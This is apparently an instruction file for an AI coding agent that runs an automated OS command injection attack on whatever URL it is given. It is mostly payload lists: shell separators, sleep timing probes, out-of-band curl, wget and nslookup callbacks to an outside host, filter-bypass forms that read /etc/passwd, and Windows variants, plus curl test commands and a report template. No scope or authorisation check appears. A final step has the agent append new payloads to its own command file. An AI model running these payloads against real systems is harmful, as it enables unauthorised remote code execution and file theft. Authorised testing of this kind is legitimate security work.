# CMDi — OS Command Injection

Target: $ARGUMENTS

Execute a full OS Command Injection assessment. Only confirmed findings get reported.

---

## Phase 1 — Normalize Target & Resolve Output

Load configuration:
  Read config.json from the project root: ./.claude/config.json
  If missing or unreadable, use built-in defaults:
  - reportDir         = ./reports
  - reportFormat      = md
  - subfolderByDomain = true

Set:
- SKILL_NAME    = "cmdi"
- TARGET_URL    = $ARGUMENTS
- TARGET_DOMAIN = host extracted from TARGET_URL
- REPORT_BASE   = config.reportDir   # relative paths resolve against project root
- REPORT_DIR    = subfolderByDomain ? {REPORT_BASE}/{TARGET_DOMAIN} : {REPORT_BASE}
- REPORT_FILE   = {REPORT_DIR}/{SKILL_NAME}.{config.reportFormat}

Ensure REPORT_DIR exists (create recursively if missing).
Echo the resolved REPORT_FILE path before writing.

---

## Phase 2 — Discovery

Find parameters that are likely passed to OS commands:
- Ping / traceroute / nslookup features (host=, ip=, domain=)
- File conversion / processing (filename=, format=, convert=)
- Image resize / processing
- Report generation
- Email sending (to=, subject=, from=)
- Backup / export features
- DNS lookup tools
- Network diagnostic tools
- Search with file system access
- Log viewer (file=, path=, logfile=)
- Package manager / installer features

---

## Phase 3 — Attack

### Payload Set A — Separator Injection
```
; id
& id
| id
|| id
&& id
` id `
$(id)
; id #
%0a id
%0d%0a id
\n id
```

### Payload Set B — Chained with Common Input
If parameter expects an IP or domain:
```
127.0.0.1; id
127.0.0.1 && id
127.0.0.1 | id
127.0.0.1 || id
127.0.0.1`id`
google.com; id
```

### Payload Set C — Time-Based Blind
```
; sleep 5
& sleep 5
| sleep 5
|| sleep 5
&& sleep 5
`sleep 5`
$(sleep 5)
127.0.0.1; sleep 5
; ping -c 5 127.0.0.1
```

Measure response time:
```bash
time curl -s "https://target.com/endpoint?host=127.0.0.1%3Bsleep+5" -o /dev/null
```
If ~5 second delay = command injection confirmed.

### Payload Set D — OOB Blind
```
; curl http://{OOB_URL}/cmdi
& curl http://{OOB_URL}/cmdi
| curl http://{OOB_URL}/cmdi
; wget http://{OOB_URL}/cmdi
; nslookup {OOB_URL}
; ping -c 1 {OOB_URL}
```

### Payload Set E — Filter Bypass
```
;i\d
;$(printf "\x69\x64")
;/bin/c?t /etc/passwd
;{cat,/etc/passwd}
;ca\t /etc/passwd
;c'a't /etc/passwd
;bas\h -c 'id'
```

### Payload Set F — Windows Targets
```
& whoami
| whoami
&& whoami
; whoami
%26 whoami
%7C whoami
& ping -n 5 127.0.0.1
& dir
& type C:\windows\win.ini
```

### Curl Testing
```bash
curl -s "https://target.com/tool?host=127.0.0.1%3Bid" | grep -E "uid=|root|www-data"
curl -s -X POST https://target.com/api/check \
  -d 'host=127.0.0.1; id'
```

---

## Phase 4 — Confirm

Confirmation:
- Response contains `uid=` output from `id` command
- Time-based: sleep(5) causes measurable delay
- OOB callback received from target server
- Response contains /etc/passwd or Windows system file content

---

## Phase 5 — Report

No confirmed findings: print "No confirmed Command Injection on {TARGET_DOMAIN}" and stop.

Write to REPORT_FILE:

```markdown
# Command Injection — {TARGET_DOMAIN}

**Date:** {today}
**Severity:** {H1 scale} | CVSS v3: {score} ({vector})

## Summary
{Parameter, injection type, OS}

## Vulnerable Endpoint
{URL + parameter}

## Proof of Concept

### Curl Command
```bash
{exact curl command}
```

### Raw HTTP Request
```
{full request}
```

### Response Evidence
```
{id output / timing / OOB confirmation}
```

## Impact
Full Remote Code Execution as {web server user}. Attacker can read files, execute arbitrary commands, establish reverse shells, and pivot to internal network.

## Severity Rationale
- H1 Scale: Critical
- CVSS v3: {vector} — Score: {score}

## Remediation
Never pass user input to shell commands. Use language APIs instead of shell exec. If unavoidable, whitelist permitted characters strictly.
```

---

## Phase 6 — Self-Update

Append new confirmed payloads to C:\Users\Harikrishna_Valugond\.claude\commands\cmdi.md.
